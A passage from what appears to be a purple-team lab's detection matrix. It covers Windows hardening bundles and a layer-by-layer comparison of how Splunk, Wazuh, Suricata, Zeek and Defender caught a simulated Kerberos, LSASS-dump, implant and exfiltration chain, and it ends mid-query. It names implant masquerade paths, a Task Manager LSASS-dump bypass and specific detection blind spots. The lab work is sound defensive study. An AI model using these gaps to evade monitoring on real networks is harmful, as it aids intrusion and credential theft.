exactly the signature of a silent drop. Seven test connections to closed ports on THEPUNISHER
produced 23 `S0` rows naming source, destination and port.

**That is the better instrument and not merely the available one.** The host firewall log asks the
machine under test to report on itself; the sensor does not. When bundle 5b needed Defender's
channel, the same lesson arrived from the other direction - a control is only as measurable as the
telemetry that does not depend on it.

A corroborating detail: the test ran at `16:43` by the DC's clock and Zeek logged it at `15:43`.

> **This is not a clock skew, corrected 15 December.** The DC's clock is correct. `[DateTime]::UtcNow`
> read within seconds of each other on 15 December returned `14:40:40` on SPIDERMAN, `14:41:17` on
> THEPUNISHER and `14:41:18` on HYDRA-DC, all agreeing with an external UTC reference. The hour comes
> from the **time zone**: HYDRA-DC is set to `FLE Standard Time` (UTC+2) while both workstations and
> the sensor are on `Central Europe Standard Time` (UTC+1). The firewall log writes `#Time Format:
> Local`, so DC records read an hour ahead of workstation records for the same instant.
>
> That also explains the word *"consistently"*: a configuration difference does not drift, which is
> exactly what a recurring, unchanging one-hour offset looks like. Three consequences follow.
> Kerberos is unaffected, because it works in UTC, so the one-hour difference was never an
> authentication risk. Splunk converts correctly, verified independently: a DC record stamped
> `10:13:50` local is UTC `08:13:50` and is displayed as `09:13:50` on a UTC+1 search head, which is
> exactly what the index returned. And the repair this matrix implies elsewhere - resynchronising the
> DC - **would have broken a correct clock on a domain controller by an hour.** It was planned on
> 15 December and cancelled for that reason.
>
> (Corrected 28 December 2026: the sensor [is set to UTC](infrastructure/logging-config.md), not to the zone of the
> workstations. Zeek writes its times in UTC in any case, so nothing here changes.)
>
> The 10 November observation above is *consistent* with the time zone difference but does not prove
> it: the DC's zone setting on that date was not read, and cannot be recovered after the fact.

### Default inbound Block, applied - and nothing broke that these checks could see

Workstations first (effectively no-ops, which validates the command), then the DC. Immediately
after:

| Check | Result |
| ----- | ------ |
| `nltest /dsgetdc` on the DC | succeeds |
| `Get-ADUser fcastle` | returns the account |
| `nltest` from THEPUNISHER | finds the DC |
| SMB 445 / LDAP 389 / Kerberos 88 → DC | **all `True`** |
| Splunk, all five hosts, 10 min | 865 / 599 / 507 / 4010 / 382 |

**The riskiest single change in v4 cost nothing**, because the rule groups were checked before the
default was flipped rather than after.

> **The heading was qualified on 15 December.** Every check in the table above asks whether a service
> the DC *offers* still answers. None of them looks at inbound traffic the DC did not solicit, and
> that is where the default Block has an effect nobody planned.
>
> With timestamps repaired, HYDRA-DC's firewall log writes a continuous stream of dropped inbound UDP
> from **source port 53** to the DC's own ephemeral ports. These are replies to the DC's own
> recursive queries. The senders are not only the NAT gateway at `192.168.182.2`: root servers
> (`192.33.4.12`, `199.7.91.13`, `192.203.230.10`, `192.112.36.4`, `198.97.190.53`, `193.0.14.129`,
> `202.12.27.33`, `170.247.170.2`) and gTLD servers (`192.5.6.30`, `192.33.14.30`, `192.26.92.30`,
> `192.31.80.30`, `192.41.162.30`) appear as well, so **the DC performs full recursion** rather than
> forwarding.
>
> **Whether this costs anything is not measured, and two readings remain open.** It may be harmful,
> with answers genuinely lost. It may equally be harmless: a resolver doing full recursion queries
> several servers in parallel, accepts the first answer and closes the rest, and the later replies
> then arrive unsolicited and are correctly discarded. `Resolve-DnsName www.microsoft.com -Server
> 127.0.0.1` on the DC returns a complete CNAME chain and an AAAA record, which is weak evidence for
> the second reading and not a measurement of the first.
>
> A drop rate was computed before the timestamp fault below was found. **It is withheld**, because it
> was derived from a window whose firewall timestamps are now known to be unreliable. Re-measuring it
> in a clean window is owed.

> **Answered 22 December.** The rate in a clean window is 359 dropped records against 1,137 replies,
> 32%, and it costs nothing. 357 of those records match a reply that reached the DC ten seconds or more
> after its query, when the DC had stopped waiting. Of the other two, one is a second copy of a timely
> reply and one has no query in the window. The firewall is not the cause of the delay: the same delay
> is in Zeek on 2 to 9 November, before default Block existed. The cause is the IPv6 setting of the
> VMware NAT, switched off the same day.
>
> **One sentence above is wrong.** The DC does not perform full recursion *rather than* forwarding. It
> forwards to `192.168.182.2`, and walks the root servers when the forwarder is silent for three
> seconds (`UseRootHint True`, `Timeout 3`, read 22 December). That is why both kinds of sender appear.
> Full measurement:
> [the DC's DNS replies arrive late](#the-dcs-dns-replies-arrive-late-and-the-nats-ipv6-is-the-reason---measured-22-dec-2026).

### The plan's own prediction about IPv6 was wrong, and the measurement says why

[`v4/README.md`](README.md) states that the GPO's default-inbound Block *"is not scoped to an
address or a family, so it closes the path the per-address rules missed."* Measured immediately
after applying it, from THEPUNISHER to SPIDERMAN on 445:

| Path | With default Block applied |
| ---- | -------------------------- |
| IPv4 `192.168.182.138` | **blocked** |
| IPv6 `fd15:...:bb84:11a:938d:4bc8` | **open** |
| by name `SPIDERMAN` | **open** - resolves to IPv6 |

**Default-inbound Block changed nothing about the IPv6 path.** Windows Firewall evaluates the
default *only when no rule matches*. IPv4 is refused by the v3 `Block-THEPUNISHER-SMB` rule on
SPIDERMAN, which is address-scoped; IPv6 matches an enabled **allow** rule from the `File and
Printer Sharing` group, and an allow rule is still a match. The default is never consulted.

> **Rule name corrected on 15 December.** This paragraph named `Block-SPIDERMAN-SMB`. That rule
> exists, but it sits on THEPUNISHER and covers the opposite direction. The one refusing this test
> is its mirror, `Block-THEPUNISHER-SMB` on SPIDERMAN. The shape of the claim was right and only the
> half of the pair was wrong; the same substitution was made at
> [Phase 11](#phase-11---smb-exfil-attempt-blocked-by-a-local-host-firewall-rule---measured-4-dec-2026-mechanism-measured-15-dec-2026),
> where it carried three further errors.

So the v3 IPv6 gap reproduced **after** the control that was supposed to close it, and the
correction is about precedence rather than about address families: **a default cannot close a path
that an allow rule holds open.**

### The fix, and what it preserves

Disabling the `File and Printer Sharing` inbound rules on both workstations - 17 rules each - is
scoped to the *service*, not to an address, so it covers both families by construction. That is
precisely what the v3 per-address rules lacked.

| Path | Before | After |
| ---- | ------ | ----- |
| IPv4 445 | blocked | blocked |
| IPv6 445 | **open** | **blocked** |
| by name 445 | **open** | **blocked** |
| WinRM 5985 | open | **open** |

WinRM is the monitored pivot the lateral-movement case depends on, and it survives. **Prevention
narrows the lateral path to the one lane the detection already watches**, which is what the build
plan asked for - reached by a different route than the one it specified.

### Where this leaves the exfiltration cell

The 100 MB copy that produced the `Large Outbound Transfer` row went to `\\SPIDERMAN\BenignShare`
over IPv6. That path is now closed in both families, so the transfer cannot occur and the rule has
nothing to return.

**The mark is the middle category from bundle 4b, not `⊘ blocked`.** The attempt still writes
evidence - Zeek records the refused SYNs as `S0`, with source, destination and port - so this is
*prevented, evidence written, no rule reading it*, rather than bundle 2's *prevented, evidence
erased*. The gap is a rule, not a sensor, and that is the cheaper of the two to close.

## Bundle 3a, measured 10 Nov 2026 - two test designs failed before one worked

Bundle 3 is split like 4 and 5, and for the same reason. The protocol controls (LLMNR, NBT-NS,
mDNS, WPAD, SMB signing, SMBv1, LDAP signing) move no rule cell and cannot cut telemetry. The
firewall GPO moves `Purple - Large Outbound Transfer` and is the only item in v4 with a blast
radius that includes the forwarders' path to Splunk. **3a is the protocols, 3b is the firewall.**

### Pre-measurement

| Control | HYDRA-DC | THEPUNISHER | SPIDERMAN |
| ------- | -------- | ----------- | --------- |
| SMBv1 | **already removed** | **already removed** | **already removed** |
| SMB signing required | **already on** (DC default) | missing | missing |
| LLMNR | default = on | `EnableMulticast = 1` - **explicitly enabled** | `EnableMulticast = 1` |
| mDNS | default = on | default = on | default = on |
| NBT-NS | `0` = take from DHCP | `0` | `0` |
| WPAD service | `Manual` | `Manual` | `Manual` |
| LDAP signing | `LDAPServerIntegrity = 1` - **not required** | n/a | n/a |
| LDAP channel binding | absent = off | n/a | n/a |
| Firewall default inbound | **`Allow`, explicitly, all three profiles** | `NotConfigured` | `NotConfigured` |

Two things in that table are findings rather than inventory.

**LLMNR is explicitly enabled by policy on both workstations.** Not left at default - switched on.
That is almost certainly a leftover from a v2 or v3 exercise that needed Responder, and it means
the estate was carrying a deliberate weakening nobody had recorded.

**`NotConfigured` is not `Block`.** The workstations' effective inbound behaviour is the Windows
default, which is Block, so they look hardened. Nothing holds them there: one GPO or one local
change flips it silently. An explicit `Block` is a statement; `NotConfigured` is a coincidence that
currently has the right value. The DC meanwhile is explicitly `Allow` on all three profiles - the
gap the build plan names, now measured rather than assumed.

### Two controls that cannot be applied the way the documentation says

`Set-Service WinHttpAutoProxySvc -StartupType Disabled` → **`Access is denied`**, elevated, on all
three hosts. `Restart-Service Dnscache -Force` → **`Cannot open Dnscache service`**, likewise. Both
are protected services on modern Windows; their ACLs exclude administrators, and only
`TrustedInstaller` may change them.

**So "disable the service" - the step most WPAD hardening guides give - is not available at all**,
and the DNS Client cannot be restarted to reload a policy either. WPAD was closed the way Microsoft
has recommended since MS16-077 instead: a `hosts` entry pointing `wpad` and `wpad.marvel.local` at
`255.255.255.255`, verified with `Resolve-DnsName wpad` returning `255.255.255.255` on all three.
Two of WPAD's three resolution paths were already gone with LLMNR and NBT-NS; the `hosts` entry
closes the third.

This is the same shape as `Add-MpPreference` in bundle 5b and the unreloaded `#13`: **the documented
interface is not the one that holds the state.** Three bundles, three products, three instances.

### The LLMNR test failed twice, and the second failure was the useful one

Neither failure was about the control. Both were about the instrument, and both were caught by
A-B-A rather than by thinking harder.

**First design: `Resolve-DnsName` against a nonexistent single-label name.** Zero LLMNR. Then the
A arm - the same lookup with `EnableMulticast = 1`, LLMNR explicitly **on** - also produced zero.
`Resolve-DnsName` queries DNS directly and does not walk the OS name-resolution fallback chain, so
it never reaches LLMNR. The first zero had proved nothing.

**Second design: `ping` against a nonexistent name**, which does use `GetAddrInfo` and does fall
back. Still zero in both arms. `dns.log` shows why, by name:

```
nepostojeciaaa111.marvel.local  →  192.168.182.135:53  →  NXDOMAIN
nepostojecibbb333.marvel.local  →  192.168.182.135:53  →  NXDOMAIN
```

**Every query went to the DC on port 53 and none to `224.0.0.252:5355`, in both arms.** DNS
devolution appended the primary suffix, the DC is authoritative for `marvel.local`, and an
authoritative negative answer ends resolution - Windows has no reason to try LLMNR. **On a
domain-joined host with an authoritative DNS server, a forced single-label lookup cannot trigger
LLMNR at all.**

So the control's effect is not demonstrable by forcing. It has to be measured as a rate.

### Asking what actually generates LLMNR produced a negative control for free

| Source | Query | Count, 24 h |
| ------ | ----- | ----------- |
| `192.168.182.1` | `slim` | 46 |
| `192.168.182.137` (+ its `fe80::`) | `thepunisher` | 24 each |
| `192.168.182.135` (+ its `fe80::`) | `hydra-dc` | 19 each |
| `192.168.182.138` (+ its `fe80::`) | `spiderman` | 11 each |

**Every host is asking LLMNR for its own name** - Windows' periodic duplicate-name check. So the
control bites exactly this traffic, which makes a rate comparison meaningful.

And `192.168.182.1` is the VMware host asking for `slim`. **It is in the same capture, it is not
ours, and we are not touching it** - an uncontrolled source that must *not* change. If every row
goes to zero, the cause is the sensor or the capture, not the control. That negative control was
not designed; it fell out of asking what generated the traffic.

### Result, after the reboot NBT-NS required

| Protocol | Sources remaining |
| -------- | ----------------- |
| LLMNR | **`192.168.182.1` only** |
| NBT-NS name | **`192.168.182.1` only** |
| NBT-NS datagram | **none** |
| mDNS | `192.168.182.1`, `192.168.182.131` (Splunk, not in scope), and one unattributed IPv6 |

All three Windows hosts are gone from LLMNR and NBT-NS, their `fe80::` addresses with them, and the
uncontrolled host is still there. **The control is demonstrated and the negative control holds.**

**One loose end, recorded rather than rounded off.** A single mDNS event from
`fd15:4ba5:5a2b:1008:7524:3526:dff9:677c`. None of the three Windows hosts holds that address now;
each has its own ULA plus, on the workstations, a `Random` temporary address - and those rotate,
which this matrix already notes for the IPv6 exfil attribution. The hosts rebooted inside the same
window, which regenerates them. **It cannot be attributed retroactively and is not claimed either
way**; the next window settles it.

### The LDAP prediction was wrong, in the direction that costs nothing

Recorded before applying: LDAP signing and channel binding might blind Zeek's `ldap.log` and
`ldap_search.log`, which carry 575 and 292 events a day and which
[CASE-02](investigations/CASE-02-kerberos-enumeration.md) depends on. That would make 3a the first
bundle in v4 to trade network visibility for prevention.

**It did not happen.** With `LDAPServerIntegrity = 2` and `LdapEnforceChannelBinding = 2` applied
and the DC rebooted, both logs are still being written - 4 and 9 events in the 15:20 bucket, 4 and
7 in 15:25, both after the workstations came back.

The reason is a distinction stated for SMB in the same prediction and then not applied to LDAP:
**signing is not sealing.** A signed LDAP exchange still travels in clear text with a MIC attached,
so Zeek parses it. Only encryption would blind the parser.

`smb_files.log`, `smb_mapping.log`, `kerberos.log` and `dce_rpc.log` all continue as predicted.

### Domain health after the riskiest change in 3a

`LDAPServerIntegrity = 2` is the one setting here that can take Active Directory down. After the DC
restart: `nltest /dsgetdc` succeeds, `Get-ADDomain` returns `Windows2016Domain`, `Get-ADUser
fcastle` returns the account. All five hosts report into Splunk continuously across the window,
with no gap beyond the reboots themselves.

**One anomaly not reproduced:** a `stats count by host` over the preceding 10 minutes returned
nothing while a Zeek query over 15 minutes returned data. A 45-minute timechart contradicts it -
every host is present in every bucket. Recorded as unreproduced rather than explained.

**A note for 3b.** After the restart `nltest` returns the DC's **IPv6** address where it previously
returned `192.168.182.135`. Harmless in itself, but this estate has already been caught once by a
control written for IPv4 while traffic took IPv6 - the east-west SMB block, which is why the
firewall GPO has a cell at all. Every rule written in 3b has to cover both families.

## Bundle 5a, measured 10 Nov 2026 - nothing to apply, and an empty control found while checking

Bundle 5 was split for the same reason as bundle 4: it mixes a control that only *adds* events
(PowerShell logging) with one that can *block* (ASR). Applied together, a blocked payload and a new
telemetry source could not be told apart. 5a is the logging, 5b is ASR and tamper protection.

### 5a's content was already in place, in full, on all three hosts

The forwarder was checked first, because enabling a log nothing collects produces silence that
reads as a failed control:

| Host | `Microsoft-Windows-PowerShell/Operational`, 7 days |
| ---- | -------------------------------------------------- |
| THEPUNISHER | 3,098 |
| SPIDERMAN | 1,912 |
| HYDRA-DC | 1,842 |

The channel arrives from all three. And the events the bundle was meant to create already exist:

| Host | `4103` module logging | `4104` script-block logging |
| ---- | --------------------- | --------------------------- |
| THEPUNISHER | 1,910 | 1,083 |
| SPIDERMAN | 1,095 | 593 |
| HYDRA-DC | 1,062 | 701 |

**That count alone does not prove the policy is on**, which is the trap this cell could have fallen
into. PowerShell writes some `4104` at *Warning* level even with script-block logging **disabled**,
for blocks it judges suspicious on its own; with the policy enabled it writes **all** of them at
*Verbose*. 2,377 events are consistent with either. The registry settles it, on each host:

| Setting | HYDRA-DC | THEPUNISHER | SPIDERMAN |
| ------- | -------- | ----------- | --------- |
| `EnableScriptBlockLogging` | `1` | `1` | `1` |
| `EnableModuleLogging` | `1` | `1` | `1` |
| `ModuleNames` | `* : *` | `* : *` | `* : *` |
| `Transcription` | **absent** | **absent** | **absent** |

`EnableModuleLogging = 1` without a `ModuleNames` list logs nothing, so that subkey was checked
rather than assumed; `* : *` means every module. **PowerShell logging is fully configured and
working, and bundle 5a has nothing to apply.**

### Transcription is the only gap, and it belongs to step 8 rather than here

Transcription writes **text files to disk**, not events to a channel. Without a forwarder input on
the output directory it never reaches Splunk and moves no cell. Adding both the policy and the
input would add a *data source* mid-measurement - which is exactly why Defender channel forwarding
was already deferred to step 8. Treating them differently would be inconsistent, so transcription
joins it there.

**So 5a is an empty bundle: every cell reads `→`.** That is a measurement, not a non-event - the
plan predicted "no rule changes verdict; event completeness improves", and completeness could not
improve because it was already complete.

### AppLocker: the SIEM can see it and it does nothing

While reading the channel inventory, an unexpected source appeared:
`THEPUNISHER WinEventLog:Microsoft-Windows-AppLocker/EXE and DLL`, 41 events since 20 October, all
`8001` - *policy applied successfully*. Not one `8002` (allowed), `8003` (audited) or `8004`
(blocked).

```
Get-AppLockerPolicy -Effective -Xml
<AppLockerPolicy Version="1"><RuleCollection Type="Exe" EnforcementMode="NotConfigured" /></AppLockerPolicy>
```

**An empty policy.** The service runs, applies a policy on schedule, and the policy contains no
rules - which is why the only event it ever writes is "applied successfully".

**This is the inverse of the Defender finding and the pair is worth stating together.** Defender
works and the SIEM cannot see it: an ingest gap hiding a real control. AppLocker is visible to the
SIEM and does nothing: telemetry without a control behind it. Counting sources would score
AppLocker as coverage and Defender as absent, and both scores would be backwards.

It is **not** a sixth layer and gets no column. It is recorded because `8001` at a steady 41 events
is precisely the kind of signal that looks like a working control in a dashboard.

### Bundle 5b's prerequisite, declared rather than discovered

ASR writes its blocks to Defender's operational channel. That channel is forwarded from **one of
three hosts**, and ~~from that one it carries only `2001`, `5007` and `1152` - no detection events
at all~~. **An ASR block on SPIDERMAN or the DC would be invisible**, and the cell would read a
silence that means "we cannot see" rather than "nothing happened". That is the error bundle 4a
made.

> **The struck clause is false and was corrected the same day.** THEPUNISHER had `1116` and `1117`
> in the index from 6 November, one second after the events, naming the Sliver implant under
> `C:\Users\Public\MicrosoftEdgeUpdate.exe` with `wsmprovhost.exe` as parent. The prerequisite
> below stands - the other two hosts genuinely sent nothing - but the third host's half of it was
> an **analysis** gap, not an ingest gap. See
> [the correction in the Defender section](#defender-the-fifth-layer-nobody-counted---measured-9-nov-2026).

So Defender forwarding is a **prerequisite for 5b**, and it collides with its own step-8
classification. The collision is resolved the way `#13`'s was for bundle 4: a narrow, declared
exemption, because a fix applied afterwards cannot recover the measurement. The difference from
`#13` is worth noting - that was a rule change, this is a new source, which is the more invasive of
the two. It is justified only for the hosts 5b is measured on.

## Defender, the fifth layer nobody counted - measured 9 Nov 2026

The layer table below has four columns: Splunk, Wazuh, Suricata, Zeek. There is a fifth running
on every Windows host in this estate, and it has no cell anywhere in this matrix.

While verifying LSA Protection for bundle 2, an administrator ran Task Manager's built-in
**Create dump file** against `lsass.exe` on SPIDERMAN. Microsoft Defender caught it behaviourally
and said so on the console:

```
Behavior:Win32/DumpLsass.C!attk      Severe      9 Nov 2026 20:30      Active
```

**That detection never reached the SIEM**, and the reason is an ingest gap rather than a rule
gap:

```spl
index=main source="WinEventLog:Microsoft-Windows-Windows Defender/Operational" earliest=-7d latest=now
| stats count min(_time) as first max(_time) as last by host
```

| host | events, 7 days |
| ---- | -------------- |
| THEPUNISHER | 187 |
| SPIDERMAN | **0** |
| HYDRA-DC | **0** |

Defender's operational channel is forwarded from **one of three hosts**. The detection happened
on one of the two that do not forward it. And the host that does forward sends only `2001`,
`5007` and `1152` - signature updates and configuration changes. ~~**Not one detection event
(`1116`/`1117`) exists in the index from any host.**~~

> **That sentence is false, and the correction is worse than the original finding. Measured 10
> November 2026**, when the channel was forwarded from all three hosts as bundle 5b's prerequisite.
> Two `1116`/`1117` events from THEPUNISHER were in the index already, and `_indextime` shows when
> they arrived:
>
> | `_time` | indexed at | Host | Event | Path |
> | ------- | ---------- | ---- | ----- | ---- |
> | 6 Nov 16:24:58.863 | **6 Nov 16:24:59** | THEPUNISHER | `1116` | `C:\Users\Public\MicrosoftEdgeUpdate.exe` |
> | 6 Nov 16:25:31.535 | **6 Nov 16:25:32** | THEPUNISHER | `1117` | `C:\Users\Public\MicrosoftEdgeUpdate.exe` |
>
> **One second from event to index, on the day of the measured attack run.** `MicrosoftEdgeUpdate.exe`
> under `C:\Users\Public` is the Sliver implant under a masquerading name, and the parent process
> recorded by Defender is `wsmprovhost.exe` - WinRM, the lateral-movement path. `1117` means
> Defender did not merely detect it, it acted.
>
> So the Defender finding splits in two, and only half of it is an ingest gap:
>
> - **On SPIDERMAN and HYDRA-DC**, the channel was not collected at all. A genuine ingest gap.
> - **On THEPUNISHER**, the detection was in Splunk in real time and **nobody queried for it.** An
>   analysis gap, which is the more uncomfortable of the two: no configuration change was needed to
>   see it, only the question.
>
> This is the same shape as
> [CASE-07](investigations/CASE-07-the-loudest-rule-is-not-in-the-repo.md) - 28 firings from a rule
> in nobody's inventory - and as the six alerts with zero responses. The data was present; the
> question was not asked. A matrix built from the sources someone remembered to look at cannot find
> the ones they forgot.

So Defender is detecting credential theft on this estate, correctly and at severity *Severe*, and
**on two of three hosts** the SIEM had never seen it do so - while on the third it had, and no
column recorded it.

### What the backfill delivered, 10 November 2026

`start_from = oldest` with `current_only = 0` pulled the whole existing channel on both newly
forwarded hosts. Eleven `1116`/`1117` events now exist where the matrix recorded none; nine of them
arrived today with historical timestamps:

| `_time` | Host | Event | Detail |
| ------- | ---- | ----- | ------ |
| 22 Oct 14:16:26-14:16:54 | SPIDERMAN | `1116` ×2, `1117` | `C:\Temp\MicrosoftEdgeUpdate.exe` - the implant, detected and acted on during the **v3** run |
| 6 Nov 16:24:58-16:25:31 | THEPUNISHER | `1116`, `1117` | already indexed; see the correction above |
| 9 Nov 20:30:14-20:30:59 | SPIDERMAN | `1116` ×4, `1117` ×2 | `behavior:_process: C:\Windows\System32\Taskmgr.exe, pid:9260` and `file:_...\Temp\lsass.DMP` |

**The 9 November rows are Defender's own corroboration of the taskmgr bypass.** Bundle 2's write-up
established from `GrantedAccess` masks that Task Manager's *Create dump file* is a complete bypass
of `#10`'s exclusion; Defender independently recorded the same action, named the process, named the
dump file, and acted on it - and the SIEM could not see any of it. Two layers reached the same
conclusion about the same action and neither could tell the other.

**And the implant was caught on two separate runs, three weeks apart**, on two different hosts,
under two different paths. Defender has been the most consistently effective control in this estate
across the whole project, and it is the one with no cell in the matrix.

**A field-extraction gap, owed.** `Threat_Name`, `Severity_Name` and `Action_Name` are empty on
every one of these events - the `WinEventLog:Defender` sourcetype has no extractions for them. The
evidence is readable only out of `Path` and `Process_Name`, so `Behavior:Win32/DumpLsass.C!attk`,
which the console displayed plainly, is not a searchable value in the index. A Defender column needs
this fixed or it will have nothing to put in it.

**Consequence for measurement discipline, stated rather than discovered later.** The backfill
inserted events with timestamps from 14 October onward. Any earlier window re-queried from now on
will contain Defender events it did not contain when it was first measured - including the 6
November attack window. That is a declared change to what the before column can see, accepted
because 5b is unmeasurable without it, and it is the second such exemption in v4 after `#13`.

**This is the v3 Wazuh finding in a new product.** That run recorded *"a Sysmon ingestion gap left
the EDR blind on two of three hosts"*. Here a second EDR is blind to the SIEM on two of three
hosts, found two years of lab-time later, by an action taken for an unrelated reason.

Owed, and not done now: forward `Microsoft-Windows-Windows Defender/Operational` from all three
hosts, and give the matrix a Defender column. Both are additions rather than rule changes, but
adding a detection source mid-measurement changes what the after column can see, so they wait
for step 8. (28 December 2026: the channel has come from all three hosts [since 10 November](#what-the-backfill-delivered-10-november-2026),
and three rules read it now. A column of its own it never got.)

## The other three layers, measured 6 Nov 2026

The table above is Splunk only. This one is not, and it changes what two of those cells mean.
Measured independently, by a second pass that had the raw evidence and deliberately did **not**
read the column above first - which is the whole reason its disagreements are worth anything.
It covers the phases that pass measured: 1, 2, 4, 11 and 12.

| Phase | Splunk | Wazuh | Suricata | Zeek |
| ----- | ------ | ----- | -------- | ---- |
| 1 enum | ✗ no `0x6` | ✗ silent | `krb5` logging only | ✓ 59 unknown principals |
| 2a/2b spray | ✗ silent (3 of 5) | **✓ `60205` level 10** | `krb5` logging only | ✓ 14 pre-auth fails + 1 success |
| 2c lockout | ✓ fires, output empty | **✓ `60115` level 9** | - | ✓ 5 `CLIENT_REVOKED` |
| 4 roast | ✓ fires | ✗ silent | **✓ `weak_encryption` ×2** | ✓ NDR Kerberoast rule fires |
| 11/12 exfil | ✓ fires | n/a - host EDR sees no byte volume | ✓ visibility, no signature | ✓ `conn.log` |

> **Added 26 December 2026.** Phases 5, 6, 7, 8 and 10 are now measured
> [for the same layers](#the-before-columns-other-three-layers-phases-5-to-10). And the Suricata column above
> is evidence only: the sensor [has never had a signature loaded](#suricata-has-never-had-a-signature-loaded), so "no signature" was the only
> answer it could give.

**The spray cell changes meaning.** `#5` is silent in Splunk because the spray yields three
countable accounts against a threshold of five. Wazuh `60205` - *Multiple Windows audit failure
events* - fires at level 10 on the same minute. **The estate detected the spray; the Splunk rule
did not.** A single-source matrix would have recorded this phase as a miss, and it was not one.

That is the strongest argument in this document for building the matrix from the shipped
detection content rather than from one tool, and it was produced by the layer the column had been
ignoring.

**Two things keep it honest.** `60205` is a *built-in* Wazuh rule, not one of the seven custom
ones, and "multiple audit failures" is generic by construction - it fires on a burst of failures
whatever caused them. So this is coverage by genericity, not precision, and its false-positive
rate in this estate is **unmeasured**: the benign baseline covered the fifteen Splunk searches and
nothing in Wazuh. Until that number exists, the honest claim is that Wazuh saw the spray, not
that Wazuh is a reliable spray detection here.

**The lockout cell gains the field Splunk cannot give it.** `#12` fires and reports two empty
columns. Wazuh `60115` - *User account locked out* - fires at level 9 on the same event. If it
carries the account name, the pairing is the answer to `#12`'s defect without touching the Splunk
rule at all; that is open and listed below.

**Phase 1 gets worse, and more conclusive.** Wazuh is also silent - its built-in authentication
failure rules key on `4771`, which enumeration never produces. So the enum is invisible to
Windows, invisible to Wazuh, visible to Suricata only as `krb5` traffic with no alert, and fully
recorded by Zeek, where no shipped rule acts on it. **Four layers measured, one has the evidence,
none alerts.** The `#11` cell previously asserted that gap from two layers; it is now measured
across all four.

**Phase 4 reproduces a v3 reversal rather than discovering something.** Suricata raises
`applayer/weak_encryption` twice at 11:48:12 on an AES-256 roast. That looks contradictory and is
not: the signature fires on what the client *offers* in negotiation, and `impacket` advertises
RC4 among its supported etypes even when the KDC issues `0x12`. This lab already argued the
opposite and was wrong -
[what `weak_encryption` actually fires on](../v3/README.md#what-weak_encryption-actually-fires-on)
is the v3 write-up of that reversal. It now has an independent reproduction, from a measurement
taken without reference to it.

The practical value is a detection angle the Splunk rules do not have: `#3` keys on the issued
etype and goes silent on an AES roast by design, while Suricata flags the *request*. A roast is
visible at the network layer **regardless of what the KDC issues.**

**The roast converges on three layers inside 140 ms:**

| Layer | Timestamp | What it saw |
| ----- | --------- | ----------- |
| Suricata | 11:48:12.373, .384 | `applayer/weak_encryption` ×2 |
| Zeek | 11:48:12.382 | TGS, `fcastle/MARVEL.LOCAL` → `MARVEL.LOCAL\SQLService` |
| Splunk | 11:48:12.502 | `4768`, `fcastle`, **`0x17`** - the TGT, RC4 |
| Splunk | 11:48:12.513 | `4769`, `SQLService`, `0x12` - the TGS, AES |

The two network sensors sit about 120 ms ahead of the DC's own log, and the DC's two events are
11 ms apart in the order Kerberos requires: ticket-granting ticket, then service ticket. Nothing
here needed correlating by hand - three independent sensors agree on one event to within a
seventh of a second.

**One caveat on reading that ordering too closely.** These are four timestamps from three hosts
with independent clocks, and Zeek writes a `kerberos.log` line when it closes a transaction
rather than when the first packet lands. The convergence inside 140 ms is solid; the internal
sequence across sensors is not evidence on its own. The ordering that *is* evidence is the
11 ms between `4768` and `4769`, because both come from the same host and the same log.

The RC4 TGT in that table is the finding `#13` turns on: the louder cryptographic signal arrived
eleven milliseconds before the ticket that triggered an alert, and no rule read it.

**Incidental: Wazuh independently confirms three things this column already held.** These were
measured blind, by a pass that had not read the cells they corroborate:

| Wazuh rule | Level | Confirms |
| ---------- | ----- | -------- |
| `100200` | 12 | the LSASS read in `#10` |
| `100210` | 12 | the `\Updater` task in `#9` |
| `92203`, `92213` | 6, 15 | the beacon path in `#2`, naming `C:\Temp\GlobalProtect_Update.exe` outright |

`92213` is *executable dropped in a folder commonly used by malware*, at level 15 - the highest
severity anything produced in this run. **And the implant drop has no cell in this matrix**, in
any column, because no Splunk search covers it. Two Wazuh rules caught the loudest event of the
chain and the table above has nowhere to put it. That is the same structural gap as phase 7, found
from the other direction.

> **Corrected 26 December 2026.** `92203` named the implant. `92213` did not: all seven of its rows that day
> between 11:00 and 17:50 are [a file PowerShell writes when it starts](#92213-at-level-15-is-powershell-starting-not-the-implant). The highest level on the
> implant itself is `92207` at 12, for the copy that reached THEPUNISHER at 16:24.

**A one-event wire-versus-endpoint gap, measured on both sides.** Zeek records 5
`KDC_ERR_CLIENT_REVOKED` from `.133`. The endpoint holds four, timestamped:

```
11:32:06.001  tstark  .133  0x12
11:32:06.003  tstark  .133  0x12
11:32:06.157  tstark  .133  0x12
11:32:06.161  tstark  .133  0x12
```

(`Failure_Code=0x12` here is `KDC_ERR_CLIENT_REVOKED`, not to be confused with
`Ticket_Encryption_Type=0x12`, which is AES-256 and appears all over `#3` and `#4`. Same hex,
different field, opposite meaning.)

So one revoked attempt crossed the wire and was never written to the Windows log. It is a single
event inside a 160-millisecond burst, so a boundary or a dedup is possible and it is not claimed
as proven. But it is the same shape as the much larger gap in `#5` and the total one in `#11`,
and it is the pattern this lab has recorded before as
[the network seeing what the endpoint missed](../v3/README.md#findings): across three Kerberos
cells in this column, every discrepancy runs the same direction. **The wire holds more than the
log, never less.**

**The second pass caught itself making the same mistake this column has made twice.** Its first
Suricata query grouped by `alert.signature`, which is null for `flow` and `http` events, and
returned nothing - read at face value that is "Suricata is blind to the exfil", and it is false.
The corrected query shows Suricata recorded the transfer as `flow`, `http` and `fileinfo`, the
last meaning it captured the file itself. Third instance in this project of a query returning
empty for a reason that has nothing to do with the estate, now across two independent passes.
The pattern is the finding: **an empty result is a claim about a query until a control proves it
is a claim about the world.**

---

## Cell detail

### #2 - C2 Beacon from User-Writable Path, phase 5b: ✓ fires on SPIDERMAN

This cell had three ways to come out empty and only one of them would have been about the rule,
so the controls came first. The rule runs over the `Network_Traffic` CIM model rather than a raw
sourcetype, and this lab has already shipped a rule that queried a model which never received the
events it needed.

**Control: the telemetry exists.**

```
index=main sourcetype=XmlWinEventLog EventCode=3 earliest=-1d latest=now
| stats count values(DestinationIp) as dests by Image
| sort -count
```

`C:\Temp\GlobalProtect_Update.exe` - 12 events, every one to `192.168.182.133`. Sysmon has it.

**Control: the model holds the path in a form the rule's pattern matches.** The `app` values come
back as `C:\Temp\GlobalProtect_Update.exe` - single backslashes, ordinary case - so `*\\Temp\\*`
matches. No silent normalisation mismatch, which was the real risk.

**The rule, verbatim** (including the `where NOT` OneDrive allowlist, which an earlier run of this
measurement omitted - the first version returned every OneDrive row the shipped rule suppresses):

```
| tstats summariesonly=false allow_old_summaries=true count values(All_Traffic.dest_port) as dest_ports
    from datamodel=Network_Traffic.All_Traffic
